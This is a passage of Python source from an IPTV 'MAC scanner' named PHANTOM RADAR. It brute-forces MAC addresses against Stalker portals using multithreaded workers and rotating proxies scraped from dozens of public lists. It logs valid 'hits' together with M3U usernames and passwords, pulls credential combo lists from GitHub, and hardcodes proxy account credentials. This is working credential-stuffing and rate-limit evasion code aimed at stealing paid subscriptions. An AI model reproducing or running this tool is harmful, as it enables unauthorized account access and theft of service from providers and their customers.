    out += ['', BAR, f'  END COMPACT REPORT — {AUTHOR_LINE}', BAR, '']
    return '\n'.join(out)


def _build_compact_mac_hit(portal, path, mac, info, proxy_label, dns=None,
                           m3u_link=None, real_host=None, m3u_user=None, m3u_pwd=None,
                           portal_data=None):
    BAR = '  # ═' * 44
    pd = portal_data or {}
    expiry = _mac_extract_expiry(info.get('info'))
    name = _mac_extract_name(info.get('profile'))
    scheme = info.get('scheme', 'http') if isinstance(info, dict) else 'http'
    out = [BAR,
           '   📡 PHANTOM RADAR  —  COMPACT MAC HIT (Bay: Entertainmet)',
           f'        SCANNER: {SCANNER_USER}',
           f'        {AUTHOR_LINE}',
           f'        {MOTTO}',
           f'        𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 MAC RECON  {VERSION_DISPLAY}', BAR,
           f'  [CAPTURED]     { _dt.datetime.now().strftime("%d.%m.%Y %H:%M:%S")}',
           f'  [TYPE]         MAC / STALKER (COMPACT)',
           f'  [PROXY]        {proxy_label}',
           f'  [VPN]          { "ENABLED · " + str( STATE.get( "vpn_country", "??")) if STATE.get("vpn_enabled") else "DISABLED"}',
           '',
           f'  PORTAL:        {portal}',
           f'  PATH:          {path}',
           f'  SCHEME:        {scheme}',
           f'  MAC:           {mac}',
           f'  DEVICE NAME:   {name}',
           f'  EXPIRY:        {expiry}']
    if m3u_link:
        out += [f'  M3U URL:       {m3u_link}',
                f'  REAL HOST:     {scheme}://{real_host}/c/',
                f'  USERNAME:      {m3u_user}',
                f'  PASSWORD:      {m3u_pwd}']
    out += ['',
            '  ─── CONTENT COUNTS (compact) ───',
            f'  LIVE CHANNELS: {pd.get("live_count", 0)}',
            f'  VOD / MOVIES:  {pd.get("vod_count", 0)}',
            f'  SERIES:        {pd.get("series_count", 0)}',
            f'  LIVE GROUPS:   {len(pd.get("live_cats", {}))}',
            f'  VOD GROUPS:    {len(pd.get("vod_cats", {}))}',
            f'  SERIES GROUPS: {len(pd.get("series_cats", {}))}',
            '',
            '  ─── COUNTRY GROUPS (flag · count) ───']
    all_cats = list(pd.get('live_cats', {}).values()) + \
        list(pd.get('vod_cats', {}).values()) + \
        list(pd.get('series_cats', {}).values())
    counts = {}
    for cn in all_cats:
        f, lbl = detect_country_flag(cn)
        if lbl:
            counts[lbl] = (f or '', counts.get(lbl, ('', 0))[1] + 1)
    if counts:
        for lbl, (f, c) in sorted(counts.items(),
                                  key=lambda kv: (kv[0] == 'Other', kv[0])):
            out.append(f'    {f or "  "} {lbl:<18}  x{c}')
    else:
        out.append('    (no recognised country groups)')
    if dns:
        out += ['',
                f'  DNS: {dns.get("ip", "-")}  {dns.get("country", "-")}  {dns.get("city", "-")}']
    out += ['', BAR, f'  END COMPACT REPORT — {AUTHOR_LINE}', BAR, '']
    return '\n'.join(out)

# ═══════════════════════════════════════════════════════════════════
#  MAC ↔ M3U CONVERTER
# ═══════════════════════════════════════════════════════════════════


def convert_mac_to_m3u(portal, mac, save_path=None,
                       proxy=None, progress_cb=None):
    return {"ok": False,
            "error": "REMOVED — ROYAL GOLDEN edition does not use MAC→M3U"}
    out = {"ok": False, "m3u_path": None, "count": 0, "token": None,
           "base_url": None, "error": None}
    mac = _mac_norm(mac)
    if not _mac_valid(mac):
        out["error"] = "invalid MAC"
        return out
    portal = str(
        portal or "").replace(
        "http://",
        "").replace(
            "https://",
        "").split("/")[0].strip()
    if not portal:
        out["error"] = "empty portal"
        return out

    base = None
    for _sch in ('https', 'http'):
        try:
            _probe = _requests.get(f"{_sch}://{portal}/portal.php",
                                   timeout=5, verify=False, allow_redirects=True,
                                   headers={'User-Agent': _ua()})
            if _probe is not None and _probe.status_code < 500:
                base = f"{_sch}://{portal}"
                try:
                    _probe.close()
                except Exception:
                    pass
                break
        except Exception:
            continue
    if not base:
        base = f"http://{portal}"

    if not save_path:
        safe = re.sub(r"[^A-Za-z0-9_.-]", "_", portal)
        save_path = _C.path.join(
            converted_dir(),
            f"MAC2M3U_{safe}_{ mac.replace( ':', '-')}.m3u")

    def _p(msg):
        try:
            if progress_cb:
                progress_cb(msg)
        except Exception:
            pass
    sess = _requests.Session()
    sess.trust_env = False
    sess.verify = False
    sess.headers.update({
        "User-Agent": "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 "
                      "(KHTML, like Gecko) MAG200 stbapp ver: 4 rev: 1812 Mobile Safari/533.3",
        "Referer": f"{base}/c/",
        "Accept": "*/*",
        "X-Requested-With": "XMLHttpRequest",
        "Cookie": f"mac={mac}; stb_lang=en; timezone=Europe/Paris;",
    })
    proxies = proxy if isinstance(proxy, dict) else (
        {"http": proxy, "https": proxy} if proxy else None)
    _p("Handshake...")
    try:
        url = f"{base}/portal.php?action=handshake&type=stb&token=&JsHttpRequest=1-xml"
        r = sess.get(url, headers={"Authorization": f"MAC {mac}"},
                     timeout=10, proxies=proxies, verify=False)
        r.raise_for_status()
        token = r.json()["js"]["token"]
        out["token"] = token
    except Exception as e:
        out["error"] = f"handshake failed: {e}"
        return out
    _p("Fetching genres...")
    group_info = {}
    try:
        r = sess.get(f"{base}/server/load.php?type=itv&action=get_genres&JsHttpRequest=1-xml",
                     headers={"Authorization": f"Bearer {token}"}, timeout=10, proxies=proxies)
        for g in r.json().get("js", []):
            group_info[g.get("id")] = g.get("title", "General")
    except Exception:
        pass
    _p("Fetching channel list...")
    channels = []
    for ch_url in (f"{base}/portal.php?type=itv&action=get_all_channels&JsHttpRequest=1-xml",
                   f"{base}/server/load.php?type=itv&action=get_all_channels&JsHttpRequest=1-xml"):
        try:
            r = sess.get(ch_url, headers={"Authorization": f"Bearer {token}"},
                         timeout=20, proxies=proxies)
            data = r.json().get("js", {})
            channels = data.get("data") or data.get("channels") or []
            if channels:
                break
        except Exception:
            continue
    if not channels:
        out["error"] = "no channels retrieved"
        return out
    _p(f"Writing {len(channels)} channels...")
    try:
        _mk(_C.path.dirname(save_path))
        with open(save_path, "w", encoding="utf-8") as f:
            f.write("#EXTM3U\n")
            f.write("# GENERATED BY: PHANTOM RADAR — Bay: Entertainmet\n")
            count = 0
            for ch in channels:
                ch_id = ch.get("id") or ch.get("stream_id")
                if not ch_id and ch.get("cmds"):
                    m = re.search(r"/ch/(\d+)", ch["cmds"][0].get("url", ""))
                    if m:
                        ch_id = m.group(1)
                if not ch_id:
                    continue
                name = ch.get("name", "Unknown")
                group = group_info.get(ch.get("tv_genre_id", "0"), "General")
                logo = ch.get("logo", "")
                play = f"{base}/play/live.php?mac={mac}&stream={ch_id}&extension=ts"
                f.write(
                    f'#EXTINF:-1 tvg-logo="{logo}" group-title="{group}",{name}\n{play}\n')
                count += 1
        out["ok"] = True
        out["count"] = count
        out["m3u_path"] = save_path
        out["base_url"] = base
        return out
    except Exception as e:
        out["error"] = f"write failed: {e}"
        return out


def convert_m3u_to_bouquet(src_m3u, dest_tv=None,
                           bouquet_name=None, progress_cb=None):
    return {"ok": False, "error": "REMOVED"}
    out = {"ok": False, "path": None, "count": 0, "error": None}
    if not src_m3u or not _C.path.isfile(src_m3u):
        out["error"] = "source M3U not found"
        return out
    name = (bouquet_name or "converted").strip()
    if not name.startswith("userbouquet."):
        name = "userbouquet." + name
    if not name.endswith(".tv"):
        name = name + ".tv"
    if not dest_tv:
        dest_tv = _C.path.join(converted_dir(), name)
    try:
        from urllib.parse import quote as _q
    except Exception:
        _q = lambda x, safe='': x
    try:
        _mk(_C.path.dirname(dest_tv))
        count = 0
        display_name = _C.path.splitext(_C.path.basename(dest_tv))[0]
        with open(src_m3u, "r", encoding="utf-8-sig", errors="ignore") as inf, \
                open(dest_tv, "w", encoding="utf-8") as outf:
            outf.write(f"#NAME {display_name}\n")
            write_next = False
            ch_name = "Unknown"
            for line in inf:
                line = line.strip()
                if not line:
                    continue
                if line.startswith("#EXTINF"):
                    parts = line.split(",")
                    ch_name = parts[-1].strip() if len(parts) > 1 else "Channel"
                    write_next = True
                elif write_next:
                    encoded = _q(line, safe="")
                    outf.write(f"#SERVICE 1:0:0:0:0:0:0:0:0:0:{encoded}\n")
                    outf.write(f"#DESCRIPTION {ch_name}\n")
                    count += 1
                    write_next = False
                    if progress_cb and count % 200 == 0:
                        try:
                            progress_cb(f"Converted {count} channels...")
                        except Exception:
                            pass
        out["ok"] = True
        out["path"] = dest_tv
        out["count"] = count
        return out
    except Exception as e:
        out["error"] = str(e)
        return out


def convert_m3u_to_xtream_list(m3u_path, out_txt=None, progress_cb=None):
    return {"ok": False, "error": "REMOVED"}
    out = {"ok": False, "path": None, "count": 0, "error": None}
    if not m3u_path or not _C.path.isfile(m3u_path):
        out["error"] = "M3U not found"
        return out
    if not out_txt:
        base = _C.path.splitext(_C.path.basename(m3u_path))[0]
        out_txt = _C.path.join(converted_dir(), f"{base}_xtream.txt")
    try:
        seen = set()
        pairs = []
        with open(m3u_path, "r", encoding="utf-8-sig", errors="ignore") as f:
            for line in f:
                if "get.php?" not in line and "player_api.php?" not in line:
                    continue
                mu = re.search(r"[?&]username=([^&]+)", line)
                mp = re.search(r"[?&]password=([^&\s]+)", line)
                if mu and mp:
                    key = f"{mu.group(1)}:{mp.group(2)}"
                    if key not in seen:
                        seen.add(key)
                        pairs.append(key)
        with open(out_txt, "w", encoding="utf-8") as f:
            for p in pairs:
                f.write(p + "\n")
        out["ok"] = True
        out["path"] = out_txt
        out["count"] = len(pairs)
        return out
    except Exception as e:
        out["error"] = str(e)
        return out


def _mac_save_hit(text):
    try:
        if not text or not text.strip():
            return False
        target = STATE.get('mac_hit_file') or ''
        if not target or not target.strip():
            safe_portal = re.sub(r'[^A-Za-z0-9_.-]', '_',
                                 str(STATE.get('mac_portal') or 'portal'))
            target = _C.path.join(
                mac_hits_dir(),
                f'ALPHA_MAC_HITS_{safe_portal}.txt')
        try:
            _mk(_C.path.dirname(target))
        except Exception:
            pass
        _nick = STATE.get('nickname', '')
        _suffix = f"\n  [NICK]  {_nick}" if _nick else ''
        _payload = (text.strip() + _suffix + '\n\n').encode('utf-8', 'ignore')
        # Try gzip first (10x smaller files), fall back to plain txt
        try:
            import gzip as _gz
            gz_target = target + '.gz'
            with _gz.open(gz_target, 'ab') as f:
                f.write(_payload)
            return True
        except Exception:
            pass
        with open(target, 'a', encoding='utf-8', errors='ignore') as f:
            f.write(_payload.decode('utf-8', 'ignore'))
            f.flush()
            try:
                _C.fsync(f.fileno())
            except Exception:
                pass
        return True
    except Exception:
        return False


_MAC_FAST_BATCH = 1


def _check_one_mac(portal, mac, proxy, auto_path, default_path):
    try:
        if auto_path:
            return _mac_auto_portal_scan(portal, mac, proxy)
        else:
            st, info = check_mac(portal, default_path, mac, proxy)
            return (default_path, st, info)
    except Exception:
        return (None, 'error', None)


def _mac_worker_loop(tid):
    portal = STATE.get('mac_portal') or ''
    if not portal:
        return
    auto_path = STATE.get('mac_auto_path', False)
    default_path = STATE.get('mac_path') or 'portal.php'
    global HIT_LIMIT_REACHED

    while not STOP_FLAG.is_set() and not EXIT_FLAG.is_set() and not HIT_LIMIT_REACHED:
        try:
            mac = MAC_QUEUE.get(timeout=0.25)
        except _queue.Empty:
            if not STATE.get('mac_autogen', True) and MAC_QUEUE.empty():
                break
            continue
        except Exception:
            _time.sleep(0.05)
            continue
        if mac is None:
            break
        _ban_wait(portal)
        mac = _mac_norm(mac)
        if not mac:
            continue

        proxy = _get_next_proxy()
        try:
            path_used, state, info = _check_one_mac(
                portal, mac, proxy, auto_path, default_path)
        except Exception:
            path_used, state, info = (None, 'error', None)
            
        _dbg_mode = False
        try:
            with STATE_LOCK:
                _dbg_mode = STATE.get('debug_mode', False)
        except Exception:
            pass
        if _dbg_mode:
            try:
                _DEBUG_FEED.append(f"[REQ] MAC {portal} | {mac} -> {proxy}\n[RES] {state} | {str(info)[:150]}")
            except Exception:
                pass

        with STATE_LOCK:
            STATE['checked'] += 1
            STATE['current_combo'] = mac
            _chk_now = STATE['checked']
            _tot_now = STATE['total']
        _stats_record(portal, 'check')
        _cpm_mark()
        if _chk_now % 500 == 0:
            try:
                _save_combo_progress(portal, _chk_now, _tot_now)
            except Exception:
                pass
        _mac_recent_add(mac, STATE.get('status_code', '?'), '-')
        if state != 'valid' or info is None:
            continue

        try:
            _min_days = int(STATE.get('min_expiry_days', 0) or 0)
            if _min_days > 0:
                _exp_str, _exp_ts = parse_expiry_robust(info.get('info'))
                if _exp_ts and 0 < _exp_ts < 9999999998:
                    _days_left = int(max(0, (_exp_ts - _time.time()) // 86400))
                    if _days_left < _min_days:
                        _mac_recent_add(mac, 'SKIP-EXP', 'EXPIRED')
                        continue
        except Exception:
            pass

        with HIT_LOCK:
            if mac in HIT_SET:
                continue
            HIT_SET.add(mac)
            with STATE_LOCK:
                STATE['hits'] += 1
                STATE['last_hit_combo'] = mac
                cur_hits = STATE['hits']
        radar_add_blip(is_hit=True)
        try:
            RADAR_BEEP.boost(3.2)
        except Exception:
            pass
        try:
            _exp_str, _ = parse_expiry_robust(info.get('info'))
        except Exception:
            _exp_str = 'LIFETIME'
        _exp_disp = _exp_str if _exp_str else "UNLIMITED"
        _mac_recent_add(mac, 'HIT', _exp_disp)
        _stats_record(portal, 'hit')
        try:
            _dedup_append(f"MAC|{portal}|{mac}")
        except Exception:
            pass
        try:
            add_saved_server('mac', portal, status='ONLINE')
        except Exception:
            pass

        # ── FAST PATH: dispatch to enrichment queue ──
        _job = {
            'kind': 'mac', 'portal': portal, 'mac': mac,
            'path': path_used, 'info': info, 'proxy': proxy}
        try:
            _ENRICH_QUEUE.put(_job, timeout=3.0)
        except _queue.Full:
            # Fallback: process synchronously so we NEVER lose a hit
            try: _enrich_mac_hit(_job)
            except Exception: pass
        _radar_beep_sequence()
        try:
            play_hit_sound()
        except Exception:
            pass
        if STATE.get('hit_limit', 0) > 0 and cur_hits >= STATE['hit_limit']:
            HIT_LIMIT_REACHED = True
            with STATE_LOCK:
                STATE['status'] = f'HIT LIMIT REACHED ({STATE["hit_limit"]})'
            STOP_FLAG.set()
            break


def _mac_preflight_test(portal, n=5, timeout=4):
    """Quick pre-flight: test up to n proxies against MAC portal before big sweep."""
    result = {'tested': 0, 'ok': 0, 'best_ms': None, 'ok_proxies': []}
    if not portal:
        return result
    try:
        with _PROXY_LOCK:
            pool = list(_PROXY_LIST)
    except Exception:
        return result
    if not pool:
        return result
    try:
        sample = _random.sample(pool, min(n, len(pool)))
    except Exception:
        return result
    url = f"http://{portal}/portal.php?type=stb&action=handshake&prehash=false&JsHttpRequest=1-xml"
    for p in sample:
        result['tested'] += 1
        t0 = _time.time()
        try:
            proxy_dict = {'http': p, 'https': p}
            r = _requests.get(
                url,
                proxies=proxy_dict,
                timeout=timeout,
                verify=False,
                allow_redirects=False,
                headers={'User-Agent': 'Mozilla/5.0 (QtEmbedded; U; Linux; C)'},
            )
            ms = int((_time.time() - t0) * 1000)
            if r is not None and r.status_code < 500:
                result['ok'] += 1
                result['ok_proxies'].append(p)
                if result['best_ms'] is None or ms < result['best_ms']:
                    result['best_ms'] = ms
        except Exception:
            continue
    return result


def _mac_spawn_workers(count):
    global MAC_WORKER_THREADS
    MAC_WORKER_THREADS = []
    count = max(1, min(256, int(count)))
    for i in range(count):
        try:
            t = _threading.Thread(
                target=_mac_worker_loop, args=(
                    i,), daemon=True, name=f"mac-w-{i}")
            t.start()
            MAC_WORKER_THREADS.append(t)
        except Exception:
            pass


def _mac_kill_workers():
    try:
        for _ in range(len(MAC_WORKER_THREADS) + 8):
            try:
                MAC_QUEUE.put_nowait(None)
            except Exception:
                break
    except Exception:
        pass


# ── ONLINE COMBO ──
ONLINE_REPO = "stephen9013-sketch/Master-combo.txt"
ONLINE_COMBO_HARDCODED = [
    "https://github.com/stephen9013-sketch/Master-combo.txt/raw/refs/heads/main/"
    "%F0%9D%97%A0%F0%9D%97%AE%F0%9D%98%80%F0%9D%98%81%F0%9D%97%B2%F0%9D%97%BF,"
    "%F0%9D%97%96%F0%9D%97%BC%F0%9D%97%BA%F0%9D%97%AF%F0%9D%97%BC,V1.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/"
    "%F0%9D%97%A0%F0%9D%97%AE%F0%9D%98%80%F0%9D%98%81%F0%9D%97%B2%F0%9D%97%BF,"
    "%F0%9D%97%96%F0%9D%97%BC%F0%9D%97%BA%F0%9D%97%AF%F0%9D%97%BC,V1.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/MasterCombo.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/master/MasterCombo.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/Master-combo.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/master/Master-combo.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/combo.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/combos.txt"]
BRAVO_COMBO_HARDCODED = [
    "https://raw.githubusercontent.com/stephen9013/BRAVO-COMBO/main/bravo.txt",
    "https://raw.githubusercontent.com/stephen9013/BRAVO-COMBO/master/bravo.txt",
    "https://raw.githubusercontent.com/stephen9013/BRAVO-COMBO/main/BRAVO.txt",
    "https://raw.githubusercontent.com/stephen9013/BRAVO-COMBO/master/BRAVO.txt",
    "https://raw.githubusercontent.com/stephen9013/BRAVO-COMBO/main/bravo_combo.txt",
    "https://raw.githubusercontent.com/stephen9013/BRAVO-COMBO/main/Bravo.txt",
    "https://github.com/stephen9013/BRAVO-COMBO/raw/main/bravo.txt",
    "https://github.com/stephen9013/BRAVO-COMBO/raw/master/bravo.txt",
    "https://raw.githubusercontent.com/stephen9013/BRAVO-COMBO/main/combo.txt",
    "https://raw.githubusercontent.com/stephen9013/BRAVO-COMBO/master/combo.txt"]
CHARLIE_COMBO_HARDCODED = [
    "https://raw.githubusercontent.com/stephen9013/CHARLIE-COMBO/main/charlie.txt",
    "https://raw.githubusercontent.com/stephen9013/CHARLIE-COMBO/master/charlie.txt",
    "https://raw.githubusercontent.com/stephen9013/CHARLIE-COMBO/main/CHARLIE.txt",
    "https://raw.githubusercontent.com/stephen9013/CHARLIE-COMBO/master/CHARLIE.txt",
    "https://raw.githubusercontent.com/stephen9013/CHARLIE-COMBO/main/charlie_combo.txt",
    "https://raw.githubusercontent.com/stephen9013/CHARLIE-COMBO/main/Charlie.txt",
    "https://github.com/stephen9013/CHARLIE-COMBO/raw/main/charlie.txt",
    "https://github.com/stephen9013/CHARLIE-COMBO/raw/master/charlie.txt",
    "https://raw.githubusercontent.com/stephen9013/CHARLIE-COMBO/main/combo.txt",
    "https://raw.githubusercontent.com/stephen9013/CHARLIE-COMBO/master/combo.txt"]
# ── PATCH v3.3.6 — MAC combo slots share the online-combo download system ──
SPARTAN_MAC_COMBO_HARDCODED = [
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/MacCombo.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/mac_combo.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/MAC.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/master/MacCombo.txt",
    "https://raw.githubusercontent.com/stephen9013/MAC-COMBO/main/spartan.txt",
    "https://raw.githubusercontent.com/stephen9013/MAC-COMBO/master/spartan.txt",
]
TITAN_MAC_COMBO_HARDCODED = [
    "https://raw.githubusercontent.com/stephen9013/MAC-COMBO/main/titan.txt",
    "https://raw.githubusercontent.com/stephen9013/MAC-COMBO/master/titan.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/MacList.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/master/MacList.txt",
]
VANGUARD_MAC_COMBO_HARDCODED = [
    "https://raw.githubusercontent.com/stephen9013/MAC-COMBO/main/vanguard.txt",
    "https://raw.githubusercontent.com/stephen9013/MAC-COMBO/master/vanguard.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/main/MacAll.txt",
    "https://raw.githubusercontent.com/stephen9013-sketch/Master-combo.txt/master/MacAll.txt",
]
ONLINE_COMBO_SLOTS = {
    'alpha': {'name': 'Master Combo', 'repo': ONLINE_REPO,
              'hardcoded': ONLINE_COMBO_HARDCODED, 'filename': 'alpha_combo_online.txt'},
    'bravo': {'name': 'BRAVO Combo', 'repo': 'stephen9013/BRAVO-COMBO',
              'hardcoded': BRAVO_COMBO_HARDCODED, 'filename': 'bravo_combo_online.txt'},
    'charlie': {'name': 'CHARLIE Combo', 'repo': 'stephen9013/CHARLIE-COMBO',
                'hardcoded': CHARLIE_COMBO_HARDCODED, 'filename': 'charlie_combo_online.txt'},
    'spartan': {'name': 'SPARTAN MAC Combo', 'repo': 'stephen9013/MAC-COMBO',
                'hardcoded': SPARTAN_MAC_COMBO_HARDCODED, 'filename': 'spartan_mac_online.txt'},
    'titan': {'name': 'TITAN MAC Combo', 'repo': 'stephen9013/MAC-COMBO',
              'hardcoded': TITAN_MAC_COMBO_HARDCODED, 'filename': 'titan_mac_online.txt'},
    'vanguard': {'name': 'VANGUARD MAC Combo', 'repo': 'stephen9013/MAC-COMBO',
                 'hardcoded': VANGUARD_MAC_COMBO_HARDCODED, 'filename': 'vanguard_mac_online.txt'},
}


def _discover_online_combo_urls(slot='alpha'):
    config = ONLINE_COMBO_SLOTS.get(slot)
    if not config:
        return []
    urls = list(config['hardcoded'])
    repo = config['repo']
    try:
        r = _requests.get(f"https://api.github.com/repos/{repo}/contents/",
                          timeout=10, headers={'User-Agent': _ua(), 'Accept': 'application/vnd.github+json'})
        if r.status_code == 200:
            data = r.json()
            if isinstance(data, list):
                items = [
                    i for i in data if i.get('type') == 'file' and i.get(
                        'name', '').lower().endswith('.txt')]
                items.sort(key=lambda x: -int(x.get('size', 0)))
                for item in items:
                    dl = item.get('download_url')
                    if dl and dl not in urls:
                        urls.insert(0, dl)
    except Exception:
        pass
    return urls


def download_online_combo(force=False, slot='alpha'):
    config = ONLINE_COMBO_SLOTS.get(slot)
    if not config:
        return None
    dest = _C.path.join(online_combo_dir(), config['filename'])
    try:
        if not force and _C.path.exists(dest):
            age = _time.time() - _C.path.getmtime(dest)
            if age < 6 * 3600 and _C.path.getsize(dest) > 1000:
                return dest
    except Exception:
        pass

    urls = []
    try:
        urls.extend(_discover_online_combo_urls(slot) or [])
    except Exception:
        pass
    try:
        urls.extend(config.get('hardcoded', []))
    except Exception:
        pass
    seen = set()
    urls = [u for u in urls if u and not (u in seen or seen.add(u))]
    if not urls:
        return None

    headers = {'User-Agent': _ua(), 'Accept': '*/*',
               'Accept-Encoding': 'gzip, deflate',
               'Cache-Control': 'no-cache'}

    for attempt in range(3):
        for url in urls:
            try:
                r = _requests.get(url, headers=headers, timeout=60,
                                  stream=True, verify=False, allow_redirects=True)
                if r.status_code != 200:
                    try:
                        r.close()
                    except Exception:
                        pass
                    continue
                tmp = dest + f'.{_PID}.{attempt}.part'
                total = 0
                with open(tmp, 'wb') as f:
                    for chunk in r.iter_content(262144):
                        if chunk:
                            f.write(chunk)
                            total += len(chunk)
                try:
                    r.close()
                except Exception:
                    pass
                if total < 500:
                    try:
                        _C.remove(tmp)
                    except Exception:
                        pass
                    continue
                try:
                    _C.replace(tmp, dest)
                except Exception:
                    _shutil.move(tmp, dest)
                return dest
            except Exception:
                continue
        _time.sleep(0.8 + attempt * 0.6)

    try:
        if _C.path.exists(dest) and _C.path.getsize(dest) > 500:
            return dest
    except Exception:
        pass
    return None


# ── CLOUDSCRAPER ──
_CS_SESSION = None
_CS_LOCK = _threading.Lock()


def _init_cloudscraper():
    global _CS_SESSION
    if not _HAS_CLOUDSCRAPER:
        return False
    try:
        with _CS_LOCK:
            if _CS_SESSION is not None:
                return True
            _CS_SESSION = _cloudscraper.create_scraper(
                browser={
                    'browser': 'chrome',
                    'platform': 'windows',
                    'desktop': True,
                    'mobile': False},
                delay=2, allow_brotli=False, debug=False)
        return True
    except Exception:
        _CS_SESSION = None
        return False


# ── PROXIES ──
_PROXY_LIST = []
_PROXY_LOCK = _threading.Lock()
_PROXY_ROT_IDX = [0]
_PROXY_ROT_LOCK = _threading.Lock()
HARDCODED_MIXED_PROXIES = [
    "geo.iproyal.com:12321:achen:123456",
    "geo.iproyal.com:12321:haa:haa123"]


def _hardcoded_proxies_normalized():
    out = []
    for raw in HARDCODED_MIXED_PROXIES:
        p = _normalize_proxy_line(raw, forced_scheme='http')
        if p:
            out.append(p)
    return out


PROXY_DOWNLOAD_CAP = 5000
PROXY_VALIDATE_WORKERS = 500
PROXY_VALIDATE_TIMEOUT = 3
PROXY_SOURCES = [
    ("https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt", "http"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt", "http"),
    ("https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/http.txt", "http"),
    ("https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt", "http"),
    ("https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt", "http"),
    ("https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt", "http"),
    ("https://raw.githubusercontent.com/UserR3X/proxy-list/main/online/http.txt", "http"),
    ("https://raw.githubusercontent.com/UserR3X/proxy-list/main/online/https.txt", "http"),
    ("https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt", "http"),
    ("https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/proxies.txt", "http"),
    ("https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all", "http"),
    ("https://www.proxy-list.download/api/v1/get?type=http", "http"),
    ("https://api.openproxylist.xyz/http.txt", "http"),
    ("https://raw.githubusercontent.com/opsxcq/proxy-list/master/list.txt", "http"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/http.txt", "http"),
    ("https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/http.txt", "http"),
    ("https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt", "socks4"),
    ("https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks4&timeout=10000&country=all", "socks4"),
    ("https://www.proxy-list.download/api/v1/get?type=socks4", "socks4"),
    ("https://api.openproxylist.xyz/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks4.txt", "socks4"),
    ("https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt", "socks5"),
    ("https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt", "socks5"),
    ("https://api.proxyscrape.com/v2/?request=getproxies&protocol=socks5&timeout=10000&country=all&simplified=true", "socks5"),
    ("https://www.proxy-list.download/api/v1/get?type=socks5", "socks5"),
    ("https://api.openproxylist.xyz/socks5.txt", "socks5"),
    ("https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks5.txt", "socks5"),
]


def _proxy_scheme_of(u):
    if not u:
        return ''
    return u.split('://', 1)[0].lower() if '://' in u else 'http'


def _normalize_proxy_line(line, forced_scheme=None):
    s = (line or '').strip()
    if not s or s.startswith('#'):
        return None
    scheme = forced_scheme or 'http'
    if '://' in s:
        return s
    if re.match(r'^([\w.\-]+):(\d{1,5})$', s):
        return f"{scheme}://{s}"
    m = re.match(r'^([^:\s@]+):([^:\s@]+)@([\w.\-]+):(\d{1,5})$', s)
    if m:
        u, p, h, port = m.groups()
        return f"{scheme}://{u}:{p}@{h}:{port}"
    m = re.match(r'^([\w.\-]+):(\d{1,5}):([^:\s]+):([^:\s]+)$', s)
    if m:
        h, port, u, p = m.groups()
        return f"{scheme}://{u}:{p}@{h}:{port}"
    return None


def _load_persisted_proxies():
    out = []
    for fp in (custom_proxy_file(), validated_proxy_file()):
        try:
            if not _C.path.isfile(fp):
                continue
            with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    p = _normalize_proxy_line(line.strip())
                    if p:
                        out.append(p)
        except Exception:
            continue
    return out


def _save_validated_proxies(proxies):
    try:
        _C.makedirs(proxy_dir(), exist_ok=True)
        tmp = validated_proxy_file() + f'.{_PID}.part'
        with open(tmp, 'w', encoding='utf-8') as f:
            for p in proxies:
                f.write(p + '\n')
        try:
            _C.replace(tmp, validated_proxy_file())
        except Exception:
            _shutil.move(tmp, validated_proxy_file())
    except Exception:
        pass


def _download_proxies(cap=PROXY_DOWNLOAD_CAP):
    by_scheme = {
        'http': set(),
        'https': set(),
        'socks4': set(),
        'socks5': set()}
    seen = set()
    total = 0
    for url, hint in PROXY_SOURCES:
        if STOP_FLAG.is_set() or total >= cap:
            break
        try:
            r = _requests.get(
                url, timeout=10, verify=False, headers={
